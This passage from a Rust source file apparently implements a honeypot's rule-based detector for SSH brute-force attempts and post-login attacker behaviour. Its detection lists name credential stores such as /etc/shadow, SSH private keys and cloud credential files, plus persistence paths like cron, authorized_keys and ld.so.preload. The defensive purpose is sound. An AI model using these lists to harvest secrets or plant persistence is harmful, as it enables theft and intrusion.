//! Deterministic, explainable, session- and campaign-level behavioral detection.
//!
//! Unlike isolated single-command embedding predictions (`intent.rs`), this layer
//! correlates SSH auth events, pre/post command lifecycles, `strace` process and
//! filesystem activity, and denied outbound network syscalls against versioned rules
//! mapped to BlackSpider's pinned MITRE ATT&CK Enterprise Linux bundle.

use std::collections::VecDeque;

use anyhow::Result;
use chrono::DateTime;
use indexmap::{IndexMap, IndexSet};
use serde::{Deserialize, Serialize};

use crate::auth::{AuthEvent, AuthResult};
use crate::cleaner::{
    NETWORK_SCHEMA_VERSION, NetworkAttempt, NetworkOutcome, NetworkSource, parse_pid_ts_and_rest,
};
use crate::events::{CleanCommand, CommandLifecycleRecord, TraceEnvelope, TraceStatus};
use crate::mitre::{MitreData, PINNED_MITRE_VERSION};

pub const DETECTION_SCHEMA_VERSION: u32 = 1;
pub const RULE_ENGINE_VERSION: &str = "1.0.0";
const AUTH_WINDOW_SECS: i64 = 300;
const MAX_TRACKED_IPS: usize = 2048;
const MAX_TRACKED_SESSIONS: usize = 2048;
const MAX_EVIDENCE_ITEMS: usize = 16;

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Severity {
    Low,
    Medium,
    High,
    Critical,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ConfidenceTier {
    Tentative,
    Moderate,
    High,
}

impl ConfidenceTier {
    pub fn from_score(score: f64) -> Self {
        if score >= 0.85 {
            Self::High
        } else if score >= 0.70 {
            Self::Moderate
        } else {
            Self::Tentative
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum AttributionSpecificity {
    ExactTechnique,
    ParentTechnique,
    TacticOnly,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct EvidenceItem {
    pub source: String,
    pub event_id: String,
    pub detail: String,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct DetectionRecord {
    pub schema_version: u32,
    pub ts: String,
    pub detection_id: String,
    pub rule_id: String,
    pub rule_version: String,
    pub mitre_data_version: String,
    pub title: String,
    pub severity: Severity,
    pub confidence: f64,
    pub confidence_tier: ConfidenceTier,
    pub confidence_rationale: String,
    pub supporting_event_ids: Vec<String>,
    pub evidence_summary: Vec<EvidenceItem>,
    pub tactic_ids: Vec<String>,
    pub technique_ids: Vec<String>,
    pub attribution_specificity: AttributionSpecificity,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub session_id: Option<String>,
    pub campaign_key: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub src_ip: Option<String>,
}

/// Metadata catalog entry for every behavioral rule.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct RuleDefinition {
    pub rule_id: &'static str,
    pub rule_version: &'static str,
    pub category: &'static str,
    pub title: &'static str,
    pub tactic_ids: &'static [&'static str],
    pub technique_ids: &'static [&'static str],
}

pub const RULE_CATALOG: &[RuleDefinition] = &[
    RuleDefinition {
        rule_id: "BS-AUTH-001",
        rule_version: "1.0.0",
        category: "password_guessing",
        title: "Repeated SSH password guessing against targeted account",
        tactic_ids: &["TA0006"],
        technique_ids: &["T1110.001"],
    },
    RuleDefinition {
        rule_id: "BS-AUTH-002",
        rule_version: "1.0.0",
        category: "password_spraying",
        title: "SSH password spraying across multiple local usernames",
        tactic_ids: &["TA0006"],
        technique_ids: &["T1110.003"],
    },
    RuleDefinition {
        rule_id: "BS-AUTH-003",
        rule_version: "1.0.0",
        category: "credential_stuffing",
        title: "SSH credential stuffing or scripted invalid-user enumeration",
        tactic_ids: &["TA0006"],
        technique_ids: &["T1110.004"],
    },
    RuleDefinition {
        rule_id: "BS-DISC-001",
        rule_version: "1.0.0",
        category: "discovery",
        title: "Correlated system, account, process, or network discovery",
        tactic_ids: &["TA0007"],
        technique_ids: &["T1033", "T1087.001", "T1082", "T1057", "T1049", "T1016"],
    },
    RuleDefinition {
        rule_id: "BS-OBF-001",
        rule_version: "1.0.0",
        category: "obfuscated_execution",
        title: "Encoded or obfuscated command execution",
        tactic_ids: &["TA0005", "TA0002"],
        technique_ids: &["T1027", "T1027.010", "T1059.004"],
    },
    RuleDefinition {
        rule_id: "BS-EXEC-001",
        rule_version: "1.0.0",
        category: "shell_chaining_interpreter",
        title: "Chained shell stages or inline scripting interpreter execution",
        tactic_ids: &["TA0002"],
        technique_ids: &["T1059", "T1059.004", "T1059.006"],
    },
    RuleDefinition {
        rule_id: "BS-C2-001",
        rule_version: "1.0.0",
        category: "download_callback",
        title: "External payload download or outbound callback attempt",
        tactic_ids: &["TA0011"],
        technique_ids: &["T1105", "T1071.001", "T1095"],
    },
    RuleDefinition {
        rule_id: "BS-PERS-001",
        rule_version: "1.0.0",
        category: "persistence",
        title: "Persistence path or local account modification attempt",
        tactic_ids: &["TA0003", "TA0004"],
        technique_ids: &["T1053.003", "T1098.004", "T1543.002", "T1546.004", "T1136.001"],
    },
    RuleDefinition {
        rule_id: "BS-CRED-001",
        rule_version: "1.0.0",
        category: "credential_access",
        title: "Sensitive credential store or secret harvesting attempt",
        tactic_ids: &["TA0006"],
        technique_ids: &["T1003.008", "T1552.001", "T1552.004"],
    },
    RuleDefinition {
        rule_id: "BS-LAT-001",
        rule_version: "1.0.0",
        category: "tunneling_lateral_movement",
        title: "SSH tunneling, proxying, or remote lateral-movement attempt",
        tactic_ids: &["TA0008", "TA0011"],
        technique_ids: &["T1021.004", "T1572", "T1090"],
    },
    RuleDefinition {
        rule_id: "BS-IMP-001",
        rule_version: "1.0.0",
        category: "destructive_impact",
        title: "Destructive wipe, service disruption, or log/history clearing attempt",
        tactic_ids: &["TA0040", "TA0005"],
        technique_ids: &["T1485", "T1489", "T1499.001", "T1070.002", "T1070.003"],
    },
];

pub struct ObservationBatch<'a> {
    pub auth_events: &'a [AuthEvent],
    pub commands: &'a [CleanCommand],
    pub lifecycles: &'a [CommandLifecycleRecord],
    pub traces: &'a [TraceEnvelope],
    pub network_attempts: &'a [NetworkAttempt],
}

// ------------------------------------------------------------ syscall parsing

#[derive(Debug, Default)]
struct TraceSignals {
    child_execs: Vec<(String, String, String)>, // (binary_base, argv_joined, line_ref)
    fs_reads: Vec<(String, String)>,            // (path, line_ref)
    fs_writes: Vec<(String, String)>,           // (path, line_ref)
    fs_deletes: Vec<(String, String)>,          // (path, line_ref)
}

fn first_quoted(s: &str) -> Option<&str> {
    let q1 = s.find('"')? + 1;
    let rest = &s[q1..];
    let q2 = rest.find('"')?;
    Some(&rest[..q2])
}

fn extract_bracket_args(s: &str) -> String {
    let Some(start) = s.find('[') else { return String::new() };
    let Some(end) = s[start..].find(']') else { return String::new() };
    s[start + 1..start + end].to_owned()
}

fn extract_trace_signals(env: &TraceEnvelope) -> TraceSignals {
    let mut sig = TraceSignals::default();
    let mut skipped_outer_wrapper = false;

    for (idx, line) in env.lines.iter().enumerate() {
        let (_, _, call) = parse_pid_ts_and_rest(line);
        let line_ref = format!("clean_syscalls.jsonl#{}#L{}", env.command_id, idx + 1);

        if let Some(after_exec) = call.strip_prefix("execve(") {
            if let Some(path) = first_quoted(after_exec) {
                let base = path.rsplit('/').next().unwrap_or(path).to_owned();
                let args = extract_bracket_args(after_exec);
                // Ignore only the first StraceRunner `/bin/bash -c` harness exec.
                if !skipped_outer_wrapper && (path == "/bin/bash" || base == "bash") && args.contains("\"-c\"") {
                    skipped_outer_wrapper = true;
                    continue;
                }
                sig.child_execs.push((base, args, line_ref));
            }
            continue;
        }

        if let Some(after_open) = call.strip_prefix("openat(").or_else(|| call.strip_prefix("open("))
            && let Some(path) = first_quoted(after_open)
        {
            let is_write = after_open.contains("O_WRONLY")
                || after_open.contains("O_RDWR")
                || after_open.contains("O_CREAT")
                || after_open.contains("O_TRUNC")
                || after_open.contains("O_APPEND");
            if is_write {
                if is_sensitive_write_path(path) {
                    sig.fs_writes.push((path.to_owned(), line_ref));
                }
            } else if is_sensitive_read_path(path) {
                sig.fs_reads.push((path.to_owned(), line_ref));
            }
            continue;
        }

        if let Some(after_unlink) = call
            .strip_prefix("unlinkat(")
            .or_else(|| call.strip_prefix("unlink("))
            .or_else(|| call.strip_prefix("rename("))
            && let Some(path) = first_quoted(after_unlink)
            && (is_sensitive_write_path(path) || path.starts_with("/var/log/"))
        {
            sig.fs_deletes.push((path.to_owned(), line_ref));
        }
    }
    sig
}

fn is_sensitive_read_path(path: &str) -> bool {
    path == "/etc/shadow"
        || path == "/etc/gshadow"
        || path == "/etc/security/opasswd"
        || path.contains("/.ssh/id_")
        || path.ends_with("/.aws/credentials")
        || path.ends_with("/.git-credentials")
        || path.ends_with("/.pgpass")
        || path.ends_with("/.env")
}

fn is_sensitive_write_path(path: &str) -> bool {
    path.starts_with("/etc/cron")
        || path.starts_with("/var/spool/cron")
        || path.contains("authorized_keys")
        || path.starts_with("/etc/systemd/system")
        || path.starts_with("/lib/systemd/system")
        || path.ends_with("/.bashrc")
        || path.ends_with("/.profile")
        || path.ends_with("/.bash_profile")
        || path == "/etc/rc.local"
        || path == "/etc/ld.so.preload"
        || path.starts_with("/etc/sudoers")
        || path.starts_with("/var/log/")
        || path.ends_with("/.bash_history")
}

// ------------------------------------------------------------ auth tracking

#[derive(Debug, Clone)]
struct AuthSample {
    epoch_secs: i64,
    event_id: String,
    username: String,
    invalid_user: bool,
}

#[derive(Debug, Default)]
struct IpAuthState {
    failures: VecDeque<AuthSample>,
    emitted_rules: IndexSet<String>,
    escalated_on_success: bool,
}

// ------------------------------------------------------------ session tracking

#[derive(Debug, Default)]
struct RuleAccumulator {
    supporting_ids: IndexSet<String>,
    evidence: Vec<EvidenceItem>,
    tactics: IndexSet<String>,
    techniques: IndexSet<String>,
    trace_corroborated: bool,
    command_corroborated: bool,
    network_corroborated: bool,
    multi_count: usize,
    specificity: Option<AttributionSpecificity>,
    last_emitted_sig: Option<String>,
}

impl RuleAccumulator {
    fn add_evidence(&mut self, event_id: &str, source: &str, detail: impl Into<String>) {
        self.supporting_ids.insert(event_id.to_owned());
        if self.evidence.len() < MAX_EVIDENCE_ITEMS
            && !self.evidence.iter().any(|e| e.event_id == event_id && e.source == source)
        {
            self.evidence.push(EvidenceItem {
                source: source.to_owned(),
                event_id: event_id.to_owned(),
                detail: detail.into(),
            });
        }
    }

    fn set_specificity(&mut self, next: AttributionSpecificity) {
        self.specificity = Some(match self.specificity {
            Some(AttributionSpecificity::ExactTechnique) => AttributionSpecificity::ExactTechnique,
            _ => next,
        });
    }

    fn signature(&self) -> String {
        format!(
            "{}:{}:{}:{}:{}",
            self.techniques.len(),
            self.tactics.len(),
            self.trace_corroborated,
            self.network_corroborated,
            self.supporting_ids.len().min(3)
        )
    }
}

#[derive(Debug, Default)]
struct SessionState {
    src_ip: Option<String>,
    discovery_domains: IndexSet<&'static str>,
    discovery: RuleAccumulator,
    obfuscation: RuleAccumulator,
    execution: RuleAccumulator,
    download_c2: RuleAccumulator,
    persistence: RuleAccumulator,
    credential_access: RuleAccumulator,
    lateral_tunnel: RuleAccumulator,
    impact: RuleAccumulator,
}

struct PendingDetection {
    rule_id: &'static str,
    severity: Severity,
    confidence: f64,
    rationale: String,
    supporting_event_ids: Vec<String>,
    evidence_summary: Vec<EvidenceItem>,
    tactic_ids: Vec<String>,
    technique_ids: Vec<String>,
    attribution_specificity: AttributionSpecificity,
    sig: String,
}

pub struct BehavioralDetector {
    mitre: MitreData,
    ip_auth: IndexMap<String, IpAuthState>,
    sessions: IndexMap<String, SessionState>,
    seq: u64,
}

impl BehavioralDetector {
    pub fn new(mitre: MitreData) -> Self {
        Self {
            mitre,
            ip_auth: IndexMap::new(),
            sessions: IndexMap::new(),
            seq: 0,
        }
    }

    pub fn from_pinned_mitre() -> Result<Self> {
        Ok(Self::new(MitreData::pinned()?))
    }

    fn next_id(&mut self, scope: &str, rule_id: &str) -> String {
        self.seq += 1;
        format!("det-{scope}-{rule_id}-{:04}", self.seq)
    }

    fn validated_tactics(&self, set: &IndexSet<String>) -> Vec<String> {
        set.iter()
            .filter(|t| self.mitre.has_tactic(t))
            .cloned()
            .collect()
    }

    fn validated_techniques(&self, set: &IndexSet<String>) -> Vec<String> {
        set.iter()
            .filter(|t| self.mitre.has_technique(t))
            .cloned()
            .collect()
    }

    fn bounded_ip(&mut self, ip: &str) -> &mut IpAuthState {
        if !self.ip_auth.contains_key(ip) && self.ip_auth.len() >= MAX_TRACKED_IPS {
            self.ip_auth.shift_remove_index(0);
        }
        self.ip_auth.entry(ip.to_owned()).or_default()
    }

    fn bounded_session(&mut self, session_id: &str, src_ip: Option<&str>) -> &mut SessionState {
        if !self.sessions.contains_key(session_id) && self.sessions.len() >= MAX_TRACKED_SESSIONS {
            self.sessions.shift_remove_index(0);
        }
        let entry = self.sessions.entry(session_id.to_owned()).or_insert_with(|| SessionState {
            src_ip: src_ip.map(str::to_owned),
            ..SessionState::default()
        });
        if entry.src_ip.is_none() && src_ip.is_some() {
            entry.src_ip = src_ip.map(str::to_owned);
        }
        entry
    }

    /// Evaluates one correlated batch of auth, command, lifecycle, trace, and network records.
    pub fn evaluate_batch(&mut self, batch: &ObservationBatch<'_>) -> Vec<DetectionRecord> {
        let mut detections = Vec::new();

        for auth in batch.auth_events {
            if let Some(d) = self.process_auth(auth) {
                detections.push(d);
            }
        }

        // Index lifecycles, trace signals, and denied network attempts by command_id.
        let mut lc_by_cmd: IndexMap<&str, &CommandLifecycleRecord> = IndexMap::new();
        for lc in batch.lifecycles {
            lc_by_cmd.insert(lc.command_id.as_str(), lc);
        }
        let mut traces_by_cmd: IndexMap<&str, Vec<&TraceEnvelope>> = IndexMap::new();
        for env in batch.traces {
            traces_by_cmd.entry(env.command_id.as_str()).or_default().push(env);
        }
        let mut nets_by_cmd: IndexMap<&str, Vec<&NetworkAttempt>> = IndexMap::new();
        let mut orphan_nets: Vec<&NetworkAttempt> = Vec::new();
        for net in batch.network_attempts {
            if let Some(cid) = net.command_id.as_deref() {
                nets_by_cmd.entry(cid).or_default().push(net);
            } else {
                orphan_nets.push(net);
            }
        }

        let mut touched_sessions: IndexMap<String, String> = IndexMap::new(); // session_id -> latest ts

        for cmd in batch.commands {
            let cid = cmd.command_id.as_deref().unwrap_or("");
            let lc = (!cid.is_empty()).then(|| lc_by_cmd.get(cid).copied()).flatten();
            let envs = if !cid.is_empty() {
                traces_by_cmd.get(cid).map(Vec::as_slice).unwrap_or(&[])
            } else {
                &[]
            };
            let nets = if !cid.is_empty() {
                nets_by_cmd.get(cid).map(Vec::as_slice).unwrap_or(&[])
            } else {
                &[]
            };
            self.ingest_command_evidence(cmd, lc, envs, nets);
            touched_sessions.insert(cmd.session.clone(), cmd.ts.clone());
        }

        // Also ingest any standalone traces or network attempts whose command was in an earlier batch.
        for env in batch.traces {
            if !touched_sessions.contains_key(&env.session_id) {
                let sig = extract_trace_signals(env);
                let nets = nets_by_cmd.get(env.command_id.as_str()).map(Vec::as_slice).unwrap_or(&[]);
                self.ingest_trace_only(&env.session_id, &env.command_id, &sig, nets);
                touched_sessions.insert(env.session_id.clone(), env.ts.clone());
            }
        }
        for net in orphan_nets {
            if let Some(sid) = net.session_id.as_deref()
                && is_external_attempt(net)
            {
                let sess = self.bounded_session(sid, None);
                sess.download_c2.tactics.insert("TA0011".into());
                sess.download_c2.network_corroborated = true;
                sess.download_c2.multi_count += 1;
                sess.download_c2.set_specificity(AttributionSpecificity::TacticOnly);
                sess.download_c2.add_evidence(
                    &format!("net:{}", sid),
                    "network_attempts",
                    format_net_detail(net),
                );
                let ts_fallback = if net.ts.is_empty() {
                    "1970-01-01T00:00:00Z".to_owned()
                } else {
                    net.ts.clone()
                };
                touched_sessions.entry(sid.to_owned()).or_insert(ts_fallback);
            }
        }

        for (sid, ts) in touched_sessions {
            detections.extend(self.flush_session_detections(&sid, &ts));
        }

        detections
    }

    fn process_auth(&mut self, auth: &AuthEvent) -> Option<DetectionRecord> {
        let src_ip = auth.src_ip.as_deref()?.trim();
        if src_ip.is_empty() {
            return None;
        }
        let campaign_key = format!("src:{src_ip}");
        let epoch = parse_epoch_secs(&auth.ts);

        match auth.auth_result {
            AuthResult::Failed => {
                let username = auth.username.as_deref().unwrap_or("").trim().to_owned();
                let invalid = auth.invalid_user.unwrap_or(false);
                let st = self.bounded_ip(src_ip);
                st.failures.push_back(AuthSample {
                    epoch_secs: epoch,
                    event_id: auth.event_id.clone(),
                    username,
                    invalid_user: invalid,
                });
                while let Some(front) = st.failures.front() {
                    if epoch - front.epoch_secs > AUTH_WINDOW_SECS {
                        st.failures.pop_front();
                    } else {
                        break;
                    }
                }

                let total = st.failures.len();
                let mut per_user: IndexMap<&str, usize> = IndexMap::new();
                let mut invalid_users: IndexSet<&str> = IndexSet::new();
                let mut valid_users: IndexSet<&str> = IndexSet::new();
                for s in &st.failures {
                    if !s.username.is_empty() {
                        *per_user.entry(s.username.as_str()).or_default() += 1;
                        if s.invalid_user {
                            invalid_users.insert(s.username.as_str());
                        } else {
                            valid_users.insert(s.username.as_str());
                        }
                    }
                }
                let distinct_users = per_user.len();
                let max_per_user = per_user.values().copied().max().unwrap_or(0);

                // Priority: invalid stuffing list -> horizontal spraying -> focused password guessing.
                let matched = if total >= 5 && distinct_users >= 5 && invalid_users.len() >= 4 {
                    Some((
                        "BS-AUTH-003",
                        "T1110.004",
                        Severity::Medium,
                        0.78,
                        format!(
                            "{total} failed logins within {AUTH_WINDOW_SECS}s across {distinct_users} distinct usernames ({} invalid accounts)",
                            invalid_users.len()
                        ),
                    ))
                } else if total >= 4 && distinct_users >= 4 && max_per_user <= 2 && valid_users.len() >= 2 {
                    Some((
                        "BS-AUTH-002",
                        "T1110.003",
                        Severity::High,
                        0.84,
                        format!(
                            "Horizontal spray: {total} failures across {distinct_users} usernames with <= {max_per_user} tries/user including local accounts"
                        ),
                    ))
                } else if total >= 5 && distinct_users <= 2 {
                    Some((
                        "BS-AUTH-001",
                        "T1110.001",
                        Severity::Medium,
                        0.78,
                        format!(
                            "Focused password guessing: {total} failed attempts against {distinct_users} username(s) within {AUTH_WINDOW_SECS}s"
                        ),
                    ))
                } else {
                    None
                }?;

                let (rule_id, tech, severity, confidence, rationale) = matched;
                let st = self.ip_auth.get_mut(src_ip)?;
                if st.emitted_rules.contains(rule_id) {
                    return None;
                }
                st.emitted_rules.insert(rule_id.to_owned());

                let mut supporting_ids = Vec::new();
                let mut evidence = Vec::new();
                for sample in st.failures.iter().take(MAX_EVIDENCE_ITEMS) {
                    supporting_ids.push(sample.event_id.clone());
                    evidence.push(EvidenceItem {
                        source: "auth_events".into(),
                        event_id: sample.event_id.clone(),
                        detail: format!("failed login user={:?} invalid={}", sample.username, sample.invalid_user),
                    });
                }
                let det_id = self.next_id(src_ip, rule_id);
                let title = RULE_CATALOG
                    .iter()
                    .find(|r| r.rule_id == rule_id)
                    .map_or("SSH authentication attack", |r| r.title)
                    .to_owned();
                Some(DetectionRecord {
                    schema_version: DETECTION_SCHEMA_VERSION,
                    ts: auth.ts.clone(),
                    detection_id: det_id,
                    rule_id: rule_id.to_owned(),
                    rule_version: RULE_ENGINE_VERSION.to_owned(),
                    mitre_data_version: PINNED_MITRE_VERSION.to_owned(),
                    title,
                    severity,
                    confidence: round4(confidence),
                    confidence_tier: ConfidenceTier::from_score(confidence),
                    confidence_rationale: rationale,
                    supporting_event_ids: supporting_ids,
                    evidence_summary: evidence,
                    tactic_ids: vec!["TA0006".into()],
                    technique_ids: vec![tech.into()],
                    attribution_specificity: AttributionSpecificity::ExactTechnique,
                    session_id: auth.session_id.clone(),
                    campaign_key,
                    src_ip: Some(src_ip.to_owned()),
                })
            }
            AuthResult::Success => {
                let st = self.ip_auth.get_mut(src_ip)?;
                while let Some(front) = st.failures.front() {
                    if epoch - front.epoch_secs > AUTH_WINDOW_SECS {
                        st.failures.pop_front();
                    } else {
                        break;
                    }
                }
                let prior_failures = st.failures.len();
                if prior_failures < 3 || st.escalated_on_success {
                    return None;
                }
                st.escalated_on_success = true;
                let rule_id = if st.emitted_rules.contains("BS-AUTH-002") {
                    "BS-AUTH-002"
                } else {
                    "BS-AUTH-001"
                };
                let tech = if rule_id == "BS-AUTH-002" { "T1110.003" } else { "T1110.001" };
                let mut supporting_ids: Vec<String> =
                    st.failures.iter().take(8).map(|f| f.event_id.clone()).collect();
                supporting_ids.push(auth.event_id.clone());
                let mut evidence: Vec<EvidenceItem> = st
                    .failures
                    .iter()
                    .take(5)
                    .map(|f| EvidenceItem {
                        source: "auth_events".into(),
                        event_id: f.event_id.clone(),
                        detail: format!("prior failure user={:?}", f.username),
                    })
                    .collect();
                evidence.push(EvidenceItem {
                    source: "auth_events".into(),
                    event_id: auth.event_id.clone(),
                    detail: format!(
                        "accepted {} login user={:?} session={:?}",
                        auth.auth_method.as_deref().unwrap_or("ssh"),
                        auth.username.as_deref().unwrap_or(""),
                        auth.session_id
                    ),
                });
                let det_id = self.next_id(src_ip, rule_id);
                let conf = 0.91;
                Some(DetectionRecord {
                    schema_version: DETECTION_SCHEMA_VERSION,
                    ts: auth.ts.clone(),
                    detection_id: det_id,
                    rule_id: rule_id.to_owned(),
                    rule_version: RULE_ENGINE_VERSION.to_owned(),
                    mitre_data_version: PINNED_MITRE_VERSION.to_owned(),
                    title: format!("Successful SSH compromise following {prior_failures} failed login attempts"),
                    severity: Severity::High,
                    confidence: conf,
                    confidence_tier: ConfidenceTier::from_score(conf),
                    confidence_rationale: format!(
                        "Corroborated auth compromise: {prior_failures} prior failures from {src_ip} within {AUTH_WINDOW_SECS}s followed by Accepted login"
                    ),
                    supporting_event_ids: supporting_ids,
                    evidence_summary: evidence,
                    tactic_ids: vec!["TA0006".into()],
                    technique_ids: vec![tech.into()],
                    attribution_specificity: AttributionSpecificity::ExactTechnique,
                    session_id: auth.session_id.clone(),
                    campaign_key,
                    src_ip: Some(src_ip.to_owned()),
                })
            }
            AuthResult::Disconnected | AuthResult::SessionEnd => None,
        }
    }

    fn ingest_command_evidence(
        &mut self,
        cmd: &CleanCommand,
        lc: Option<&CommandLifecycleRecord>,
        traces: &[&TraceEnvelope],
        nets: &[&NetworkAttempt],
    ) {
        let cmd_id = cmd
            .command_id
            .as_deref()
            .filter(|s| !s.is_empty())
            .unwrap_or("cmd-unknown");
        let cmd_text = cmd.cmd.trim();
        let lower = cmd_text.to_ascii_lowercase();
        let words: Vec<&str> = lower.split_whitespace().collect();

        let mut merged_sig = TraceSignals::default();
        for env in traces {
            let s = extract_trace_signals(env);
            merged_sig.child_execs.extend(s.child_execs);
            merged_sig.fs_reads.extend(s.fs_reads);
            merged_sig.fs_writes.extend(s.fs_writes);
            merged_sig.fs_deletes.extend(s.fs_deletes);
        }

        let is_real_traced = lc.is_some_and(|l| {
            matches!(l.trace_status, TraceStatus::Captured | TraceStatus::Truncated)
        });
        let sess = self.bounded_session(&cmd.session, cmd.src_ip.as_deref());

        // 1. Discovery (`BS-DISC-001`)
        classify_discovery(cmd_text, &lower, &words, &merged_sig, cmd_id, is_real_traced, sess);

        // 2. Obfuscated command execution (`BS-OBF-001`)
        classify_obfuscation(cmd, &lower, &merged_sig, cmd_id, is_real_traced, sess);

        // 3. Shell chaining / inline interpreter execution (`BS-EXEC-001`)
        classify_execution(cmd_text, &lower, &words, &merged_sig, cmd_id, sess);

        // 4. Download / outbound callback (`BS-C2-001`)
        classify_download_c2(&lower, &words, &merged_sig, nets, cmd_id, sess);

        // 5. Persistence modification attempts (`BS-PERS-001`)
        classify_persistence(cmd_text, &lower, &words, &merged_sig, cmd_id, sess);

        // 6. Credential access attempts (`BS-CRED-001`)
        classify_credential_access(&lower, &words, &merged_sig, cmd_id, sess);

        // 7. Tunneling, proxying, lateral movement (`BS-LAT-001`)
        classify_lateral_tunnel(&lower, &words, &merged_sig, nets, cmd_id, sess);

        // 8. Destructive impact & log/history clearing (`BS-IMP-001`)
        classify_impact(cmd_text, &lower, &words, &merged_sig, cmd_id, sess);
    }

    fn ingest_trace_only(
        &mut self,
        session_id: &str,
        command_id: &str,
        sig: &TraceSignals,
        nets: &[&NetworkAttempt],
    ) {
        let sess = self.bounded_session(session_id, None);
        for (path, lref) in &sig.fs_reads {
            sess.credential_access.tactics.insert("TA0006".into());
            sess.credential_access.trace_corroborated = true;
            sess.credential_access.multi_count += 1;
            if path.contains("shadow") || path.ends_with("opasswd") {
                sess.credential_access.techniques.insert("T1003.008".into());
                sess.credential_access.set_specificity(AttributionSpecificity::ExactTechnique);
            } else if path.contains("id_") {
                sess.credential_access.techniques.insert("T1552.004".into());
                sess.credential_access.set_specificity(AttributionSpecificity::ExactTechnique);
            } else {
                sess.credential_access.techniques.insert("T1552.001".into());
                sess.credential_access.set_specificity(AttributionSpecificity::ExactTechnique);
            }
            sess.credential_access.add_evidence(lref, "syscalls", format!("openat read {path}"));
        }
        for net in nets {
            if is_external_attempt(net) {
                sess.download_c2.tactics.insert("TA0011".into());
                sess.download_c2.network_corroborated = true;
                sess.download_c2.multi_count += 1;
                sess.download_c2.set_specificity(AttributionSpecificity::TacticOnly);
                sess.download_c2.add_evidence(
                    command_id,
                    "network_attempts",
                    format_net_detail(net),
                );
            }
        }
    }

    fn flush_session_detections(&mut self, session_id: &str, ts: &str) -> Vec<DetectionRecord> {
        let Some(sess) = self.sessions.get(session_id) else { return Vec::new() };
        let src_ip = sess.src_ip.clone();
        let campaign_key = src_ip
            .as_deref()
            .map_or_else(|| format!("sess:{session_id}"), |ip| format!("src:{ip}"));

        // Snapshot rule emission candidates to compute deterministic IDs without double mutable borrow.
        let mut pending: Vec<PendingDetection> = Vec::new();

        // 1. Discovery
        if (sess.discovery_domains.len() >= 2 || sess.discovery.multi_count >= 3)
            && sess.discovery.last_emitted_sig.as_deref() != Some(&sess.discovery.signature())
        {
            let sig = sess.discovery.signature();
            let conf = calibrate_score(0.72, sess.discovery.trace_corroborated, false, sess.discovery_domains.len().saturating_sub(1));
            let sev = if sess.discovery_domains.len() >= 3 { Severity::Medium } else { Severity::Low };
            let spec = if sess.discovery.techniques.is_empty() {
                AttributionSpecificity::TacticOnly
            } else {
                AttributionSpecificity::ExactTechnique
            };
            let rationale = format!(
                "Session executed {} discovery action(s) across {} distinct domains ({:?}){}",
                sess.discovery.multi_count,
                sess.discovery_domains.len(),
                sess.discovery_domains.iter().copied().collect::<Vec<_>>(),
                if sess.discovery.trace_corroborated { ", corroborated by syscall trace" } else { "" }
            );
            pending.push(PendingDetection {
                rule_id: "BS-DISC-001",
                severity: sev,
                confidence: conf,
                rationale,
                supporting_event_ids: sess.discovery.supporting_ids.iter().cloned().collect(),
                evidence_summary: sess.discovery.evidence.clone(),
                tactic_ids: self.validated_tactics(&sess.discovery.tactics),
                technique_ids: self.validated_techniques(&sess.discovery.techniques),
                attribution_specificity: spec,
                sig,
            });
        }

        // Evaluate standard single-domain rules uniformly via descriptors.
        let specs: Vec<(&'static str, &RuleAccumulator, Severity, f64)> = vec![
            ("BS-OBF-001", &sess.obfuscation, Severity::High, 0.80),
            ("BS-EXEC-001", &sess.execution, Severity::Medium, 0.72),
            ("BS-C2-001", &sess.download_c2, Severity::High, 0.68),
            ("BS-PERS-001", &sess.persistence, Severity::High, 0.78),
            ("BS-CRED-001", &sess.credential_access, Severity::High, 0.82),
            ("BS-LAT-001", &sess.lateral_tunnel, Severity::High, 0.76),
            ("BS-IMP-001", &sess.impact, Severity::Critical, 0.85),
        ];

        for (rule_id, acc, base_sev, base_conf) in specs {
            if acc.supporting_ids.is_empty() {
                continue;
            }
            let sig = acc.signature();
            if acc.last_emitted_sig.as_deref() == Some(&sig) {
                continue;
            }
            let mut spec = acc.specificity.unwrap_or(AttributionSpecificity::TacticOnly);
            let techniques = if spec == AttributionSpecificity::TacticOnly {
                Vec::new()
            } else {
                let v = self.validated_techniques(&acc.techniques);
                if v.is_empty() {
                    spec = AttributionSpecificity::TacticOnly;
                }
                v
            };
            let conf = calibrate_score(
                base_conf,
                acc.trace_corroborated,
                acc.network_corroborated,
                acc.multi_count.saturating_sub(1),
            );
            let sev = if !acc.network_corroborated && !acc.trace_corroborated && base_sev == Severity::High {
                Severity::Medium
            } else {
                base_sev
            };
            let rationale = format!(
                "Observed {} matching evidence item(s) (command={}, syscall_trace={}, network={}; attribution={:?})",
                acc.supporting_ids.len(),
                acc.command_corroborated,
                acc.trace_corroborated,
                acc.network_corroborated,
                spec
            );
            pending.push(PendingDetection {
                rule_id,
                severity: sev,
                confidence: conf,
                rationale,
                supporting_event_ids: acc.supporting_ids.iter().cloned().collect(),
                evidence_summary: acc.evidence.clone(),
                tactic_ids: self.validated_tactics(&acc.tactics),
                technique_ids: techniques,
                attribution_specificity: spec,
                sig,
            });
        }

        let mut out = Vec::with_capacity(pending.len());
        for p in pending {
            if let Some(sess_mut) = self.sessions.get_mut(session_id) {
                let target = match p.rule_id {
                    "BS-DISC-001" => &mut sess_mut.discovery,
                    "BS-OBF-001" => &mut sess_mut.obfuscation,
                    "BS-EXEC-001" => &mut sess_mut.execution,
                    "BS-C2-001" => &mut sess_mut.download_c2,
                    "BS-PERS-001" => &mut sess_mut.persistence,
                    "BS-CRED-001" => &mut sess_mut.credential_access,
                    "BS-LAT-001" => &mut sess_mut.lateral_tunnel,
                    _ => &mut sess_mut.impact,
                };
                target.last_emitted_sig = Some(p.sig);
            }
            let title = RULE_CATALOG
                .iter()
                .find(|r| r.rule_id == p.rule_id)
                .map_or("Behavioral detection", |r| r.title)
                .to_owned();
            let det_id = self.next_id(session_id, p.rule_id);
            out.push(DetectionRecord {
